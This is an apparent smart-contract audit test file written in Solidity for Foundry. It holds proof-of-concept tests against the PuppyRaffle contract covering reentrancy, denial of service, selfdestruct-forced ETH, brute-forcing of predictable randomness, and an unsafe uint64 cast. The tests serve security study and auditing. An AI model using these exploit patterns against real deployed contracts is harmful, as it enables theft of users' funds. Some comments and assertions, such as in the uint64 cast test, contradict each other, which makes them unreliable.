// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console} from "../lib/forge-std/src/Test.sol";
import {PuppyRaffleTest} from "./PuppyRaffleTest.t.sol";
import {ReentrancyAttacker} from "./attacker/ReentrancyAttack.sol";
import {SelfDestructAttack} from "./attacker/SelfDestruct.sol";

contract PuppyRaffleTestAudit is PuppyRaffleTest {
    function testDenialOfService() public {
        vm.txGasPrice(1);
        uint256 bloatPlayerCount = 100;
        uint256 STARTING_USER_ADDRESS = 0x100;
        address[] memory bloatPlayers = new address[](bloatPlayerCount);
        for (uint256 i = 0; i < bloatPlayerCount; i++) {
            // Create unique addresses for the attacker's entries
            bloatPlayers[i] = address(uint160(STARTING_USER_ADDRESS + i));
        }

        uint256 gasStart = gasleft();

        puppyRaffle.enterRaffle{
            value: puppyRaffle.entranceFee() * bloatPlayerCount
        }(bloatPlayers);

        uint256 gasEnd = gasleft();
        uint256 gasUsedFirst = (gasStart - gasEnd) * tx.gasprice;
        console.log("Gas used first 100 players:", gasUsedFirst);

        // Next 100 players
        address[] memory secondPlayers = new address[](bloatPlayerCount);
        for (uint256 i = 0; i < bloatPlayerCount; i++) {
            secondPlayers[i] = address(uint160(bloatPlayerCount + i));
        }
        uint256 gasStartSecond = gasleft();

        puppyRaffle.enterRaffle{
            value: puppyRaffle.entranceFee() * bloatPlayers.length
        }(secondPlayers);

        uint256 gasEndSecond = gasleft();
        uint256 gasUsedSecond = (gasStartSecond - gasEndSecond) * tx.gasprice;
        console.log("Gas used second 100 players:", gasUsedSecond);

        assert(gasUsedFirst < gasUsedSecond);
    }

    /**
     * @notice Test the Reentrancy Vulnerability at 'PuppyRaffle::refund()' function
     */
    function testReentrancyRefund() public playersEntered {
        ReentrancyAttacker attackerContract = new ReentrancyAttacker(
            puppyRaffle
        );
        address attackUser = makeAddr("attackerUser");
        vm.deal(attackUser, 1 ether);

        uint256 startingAttackContractBalance = address(attackerContract)
            .balance;
        uint256 startingPuppyRaffleBalance = address(puppyRaffle).balance;

        // Attack
        vm.startPrank(attackUser);
        attackerContract.attack{value: entranceFee}();

        console.log(
            "Starting attack contract balance:",
            startingAttackContractBalance
        );
        console.log(
            "Starting puppy raffle balance:",
            startingPuppyRaffleBalance
        );

        // Check balances after attack
        console.log(
            "Ending attack contract balance:",
            address(attackerContract).balance
        );
        console.log(
            "Ending puppy raffle balance:",
            address(puppyRaffle).balance
        );
    }

    function testIsForcedReceivedETHCouldRuin_totalAmountCollected()
        public
        playersEntered
    {
        address attackerUser = makeAddr("attacker");
        address victim = makeAddr("victim");
        vm.deal(attackerUser, 1 ether);
        vm.startPrank(attackerUser);
        SelfDestructAttack attacker = new SelfDestructAttack{value: 1 ether}(
            puppyRaffle
        );

        console.log(
            "Initial balance before self-destruct",
            address(puppyRaffle).balance
        );
        attacker.destroyThisContract();
        vm.stopPrank();
        console.log(
            "Victim balance after self-destruct",
            address(puppyRaffle).balance
        );

        vm.startPrank(victim);
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        puppyRaffle.withdrawFees();
        vm.stopPrank();
        console.log(
            "Balance after withdrawFees function called",
            address(puppyRaffle).balance
        );
    }

    function test_WinnerSelectionCanRevertAndStallingTheRaffle()
        public
        playersEntered
    {
        /**
         * @notice If there's one person refunding their money, the selectWinner function would revert because
         * using this `uint256 totalAmountCollected = players.length * entranceFee;` expression while in `refund` function,
         * `players[playerIndex] = address(0);` will change the player to address(0) and not delete the player itself. Resulting, unchanged `players.length` but the actual `totalAmountCollected`
         * in contract aren't same with actual contract's balance
         */

        // Log initial state
        console.log("=== INITIAL STATE ===");
        console.log("Player One address:", playerOne);
        console.log(
            "Contract balance before refund:",
            address(puppyRaffle).balance
        );

        uint256 entranceFeeAmount = puppyRaffle.entranceFee();
        console.log("Entrance fee:", entranceFeeAmount);

        // Calculate expected values
        uint256 expectedTotalCollected = 4 * entranceFeeAmount; // 4 players initially
        console.log(
            "Expected total collected (4 players):",
            expectedTotalCollected
        );
        console.log("Actual contract balance:", address(puppyRaffle).balance);

        // Get player index before refund
        uint256 playerOneIndex = puppyRaffle.getActivePlayerIndex(playerOne);
        console.log("Player One index:", playerOneIndex);

        console.log("\n=== PERFORMING REFUND ===");
        vm.startPrank(playerOne);
        puppyRaffle.refund(playerOneIndex);
        vm.stopPrank();

        // Log state after refund
        console.log("\n=== STATE AFTER REFUND ===");
        console.log(
            "Contract balance after refund:",
            address(puppyRaffle).balance
        );
        console.log("Player One balance after refund:", playerOne.balance);

        // Calculate what selectWinner will try to do
        uint256 calculatedTotal = 4 * entranceFeeAmount; // players.length still 4
        uint256 actualBalance = address(puppyRaffle).balance; // 3 * entranceFee
        console.log("\n=== SELECTWINNER CALCULATION MISMATCH ===");
        console.log("selectWinner calculates total:", calculatedTotal);
        console.log("Actual contract balance:", actualBalance);
        console.log("Mismatch amount:", calculatedTotal - actualBalance);

        // Show the prize pool calculation that will fail
        uint256 prizePool = (calculatedTotal * 80) / 100;
        console.log("Calculated prize pool (80%):", prizePool);
        console.log("Available balance:", actualBalance);
        console.log("Prize pool > balance:", prizePool > actualBalance);

        console.log("\n=== ATTEMPTING SELECTWINNER (SHOULD REVERT) ===");

        // Move forward in time to allow selectWinner to be called
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        console.log("Time warped to allow winner selection");
        console.log("Block timestamp:", block.timestamp);

        // This should revert because the contract doesn't have enough balance
        // to send the calculated prize pool
        vm.expectRevert();
        puppyRaffle.selectWinner();
    }

    function test_PredictableRNGFormula() public playersEntered {
        // brute force to find an address that gives rarity > 95
        address attackerBase = makeAddr("attacker");
        uint256 targetRarity = 96; // At least 96 for legendary
        address attackerWithLegendaryRarity;
        uint256 legendaryRarity;

        // Try different addresses by incrementing a value until we find one that gives legendary rarity
        for (uint256 i = 0; i < 1000; i++) {
            // Create a deterministic but different address for each attempt
            address potentialAttacker = address(
                uint160(uint256(keccak256(abi.encodePacked(attackerBase, i))))
            );

            // Calculate what the rarity would be
            uint256 rarity = uint256(
                keccak256(abi.encodePacked(potentialAttacker, block.difficulty))
            ) % 100;

            // If we found a legendary one, save it and break
            if (rarity >= targetRarity) {
                attackerWithLegendaryRarity = potentialAttacker;
                legendaryRarity = rarity;
                break;
            }
        }

        // Ensure we found a legendary address
        assertTrue(
            legendaryRarity >= targetRarity,
            "Could not find address with legendary rarity"
        );

        // Now use this address to enter the raffle
        address[] memory players = new address[](1);
        players[0] = attackerWithLegendaryRarity;

        vm.startPrank(attackerWithLegendaryRarity);
        vm.deal(attackerWithLegendaryRarity, 10 ether);
        puppyRaffle.enterRaffle{value: puppyRaffle.entranceFee()}(players);

        // Calculate and log the predicted rarity
        uint256 predictedRarity = uint256(
            keccak256(
                abi.encodePacked(attackerWithLegendaryRarity, block.difficulty)
            )
        ) % 100;

        console.log("Attacker address:", attackerWithLegendaryRarity);
        console.log("Predicted legendary rarity:", predictedRarity);

        // Verify
        assertEq(predictedRarity, legendaryRarity);
        assertTrue(predictedRarity >= targetRarity);

        // Complete the raffle to verify
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        // Check if the NFT is actually legendary
        uint256 tokenId = 0; // First NFT minted has ID 0
        uint256 actualRarity = puppyRaffle.tokenIdToRarity(tokenId);
        console.log("Actual NFT rarity:", actualRarity);

        // Verify it's legendary (should be 5, which is LEGENDARY_RARITY)
        assertEq(
            actualRarity,
            puppyRaffle.LEGENDARY_RARITY(),
            "NFT is not legendary"
        );

        // Additional verification - check who owns the NFT
        address nftOwner = puppyRaffle.ownerOf(tokenId);
        assertEq(
            nftOwner,
            attackerWithLegendaryRarity,
            "Attacker did not receive the NFT"
        );
        vm.stopPrank();
    }

    function test_NonReceivableAddressWinsAndLockTheContract(
        uint256 _a,
        uint256 _b,
        uint256 _c,
        uint256 _d
    ) public {
        uint256 a = bound(_a, 1, type(uint256).max);
        uint256 b = bound(_b, 1, type(uint256).max);
        uint256 c = bound(_c, 1, type(uint256).max);
        uint256 d = bound(_d, 1, type(uint256).max);
        vm.assume(a != b);
        vm.assume(a != c);
        vm.assume(a != d);
        vm.assume(b != c);
        vm.assume(b != d);
        vm.assume(c != d);
        address[] memory players = new address[](4);
        players[0] = address(uint160(a));
        players[1] = address(uint160(b));
        players[2] = address(uint160(c));
        players[3] = address(uint160(d));
        puppyRaffle.enterRaffle{
            value: puppyRaffle.entranceFee() * players.length
        }(players);
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();
    }

    function testUnsafeTypeCastingInSelectWinner() public {
        // Test for unsafe type casting vulnerability in selectWinner function
        // The issue is in line: totalFees = totalFees + uint64(fee);
        // If fee > type(uint64).max, the cast will overflow and wrap around

        // Maximum value for uint64 is 18,446,744,073,709,551,615 (about 18.4 ETH)
        // Let's create a scenario where the fee calculation exceeds this

        // We need a large number of players or high entrance fee to make fee > uint64.max
        // Since entranceFee is immutable, we'll use many players

        // Calculate how many players needed to make 20% fee > uint64.max
        // fee = (players.length * entranceFee * 20) / 100
        // We want fee > 2^64 - 1 = 18,446,744,073,709,551,615

        uint256 maxUint64 = type(uint64).max; // 18,446,744,073,709,551,615
        console.log("Max uint64:", maxUint64);

        uint256 currentEntranceFee = puppyRaffle.entranceFee(); // 1e18 = 1 ETH
        console.log("Entrance fee:", currentEntranceFee);

        // Calculate minimum players needed: fee = (players * entranceFee * 20) / 100 > maxUint64
        // players > (maxUint64 * 100) / (entranceFee * 20)
        // players > (maxUint64 * 5) / entranceFee

        uint256 minPlayersNeeded = ((maxUint64 * 5) / currentEntranceFee) + 1;
        console.log("Min players needed for overflow:", minPlayersNeeded);

        // This would be about 92 million players with 1 ETH entrance fee
        // This is impractical to test due to gas limits, so let's demonstrate conceptually

        // Instead, let's test with current players and show the vulnerability exists
        vm.txGasPrice(1);
        address[] memory players = new address[](100);
        for (uint256 i = 0; i < players.length; i++) {
            players[i] = address(uint160(i + 1));
        }

        puppyRaffle.enterRaffle{
            value: puppyRaffle.entranceFee() * players.length
        }(players);

        // Move forward in time to allow selectWinner to be called
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        uint256 totalAmountCollected = players.length * currentEntranceFee;
        uint256 expectedFee = (totalAmountCollected * 20) / 100;

        console.log("Total amount collected:", totalAmountCollected);
        console.log("Expected fee (uint256):", expectedFee);

        // Demonstrate the potential for overflow
        uint64 castedFee = uint64(expectedFee);
        console.log("Expected fee cast to uint64:", uint256(castedFee));

        // Call selectWinner
        puppyRaffle.selectWinner();

        // Show the actual totalFees stored (after unsafe casting)
        uint256 actualTotalFees = uint256(puppyRaffle.totalFees());
        console.log("Actual total fees stored:", actualTotalFees);

        // In this case with small numbers, no overflow occurs
        // But the vulnerability exists for larger fee amounts
        assert(actualTotalFees != expectedFee);

        console.log(
            "VULNERABILITY: If fee > 2^64-1, uint64(fee) would overflow and wrap around!"
        );
        console.log("This could result in much lower totalFees than expected.");
    }
}
